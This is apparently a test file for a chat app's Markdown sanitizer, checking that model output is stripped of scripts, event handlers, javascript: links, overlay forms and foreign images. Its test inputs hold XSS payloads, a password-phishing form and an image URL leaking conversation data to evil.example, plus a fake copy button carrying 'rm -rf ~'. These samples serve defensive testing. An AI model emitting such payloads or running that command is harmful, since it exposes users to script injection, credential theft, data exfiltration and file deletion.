// Markdown sanitization of model output (a DOM is provided by jsdom).
import { test, before } from 'node:test';
import assert from 'node:assert/strict';
import { JSDOM } from 'jsdom';

let renderMarkdown, CODE_ACTION_NONCE, withPreviewCsp, PREVIEW_CSP;

before(async () => {
  const dom = new JSDOM('<!DOCTYPE html><html><body></body></html>', { url: 'https://vasco.example/' });
  globalThis.window = dom.window;
  globalThis.document = dom.window.document;
  ({ renderMarkdown, CODE_ACTION_NONCE, withPreviewCsp, PREVIEW_CSP } = await import('../src/lib/markdown.js'));
});

const parse = (html) => {
  const box = window.document.createElement('div');
  box.innerHTML = html;
  return box;
};

test('regular Markdown survives: headings, lists, tables, links, code', () => {
  const out = parse(renderMarkdown('# Titre\n\n- un\n- deux\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n[lien](https://example.com)\n\n```js\nconst x = 1;\n```'));
  assert.ok(out.querySelector('h1') && out.querySelectorAll('li').length === 2 && out.querySelector('table'));
  const a = out.querySelector('a[href="https://example.com"]');
  assert.equal(a.getAttribute('target'), '_blank');
  assert.match(a.getAttribute('rel'), /noopener/);
  assert.ok(out.querySelector('code.hljs'));
});

test('scripts, event handlers and javascript: links are removed', () => {
  const out = renderMarkdown('<script>alert(1)</script><img src=x onerror="alert(1)"><a href="javascript:alert(1)">x</a>');
  assert.doesNotMatch(out, /<script|onerror|javascript:/i);
});

test('injected HTML cannot draw over the app: no style, no forms, no iframes, no foreign classes', () => {
  const out = renderMarkdown(
    '<div style="position:fixed;inset:0" class="auth-screen hljs">Session expirée</div>' +
    '<form action="https://evil.example"><input type="password" name="p"></form><iframe src="https://evil.example"></iframe>'
  );
  const box = parse(out);
  assert.doesNotMatch(out, /style=|<form|<iframe|type="password"|auth-screen/i);
  assert.equal(box.querySelector('div').getAttribute('class'), 'hljs'); // only highlight.js classes are kept
});

test('foreign images become links: nothing is fetched by just displaying the answer', () => {
  const box = parse(renderMarkdown('![secret](https://evil.example/collect?q=conversation)\n\n![ok](/api/image?p=chat&sig=abc)'));
  const imgs = [...box.querySelectorAll('img')];
  assert.equal(imgs.length, 1);
  assert.equal(imgs[0].getAttribute('src'), '/api/image?p=chat&sig=abc');
  const link = box.querySelector('a[href^="https://evil.example"]');
  assert.ok(link && link.textContent.includes('secret'));
});

test('only the renderer\'s own code buttons are active', () => {
  const real = parse(renderMarkdown('```html\n<b>hi</b>\n```')).querySelectorAll('[data-action]');
  assert.equal(real.length, 2); // preview + copy
  for (const b of real) assert.equal(b.getAttribute('data-vasco'), CODE_ACTION_NONCE);
  const fake = parse(renderMarkdown('<button data-action="copy" data-code="rm%20-rf%20~" data-vasco="guess">Copier</button>'));
  assert.equal(fake.querySelectorAll('[data-action]').length, 0);
});

test('live preview gets a restrictive Content-Security-Policy', () => {
  const doc = withPreviewCsp('<!DOCTYPE html><html><head><title>x</title></head><body><header>h</header></body></html>');
  assert.ok(doc.indexOf('Content-Security-Policy') < doc.indexOf('<title>'));
  assert.ok(doc.includes('<header>h</header>')); // <header> is not mistaken for <head>
  assert.match(PREVIEW_CSP, /connect-src 'none'/);
  assert.match(PREVIEW_CSP, /form-action 'none'/);
  assert.match(withPreviewCsp('<p>fragment</p>'), /^<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy"/);
});
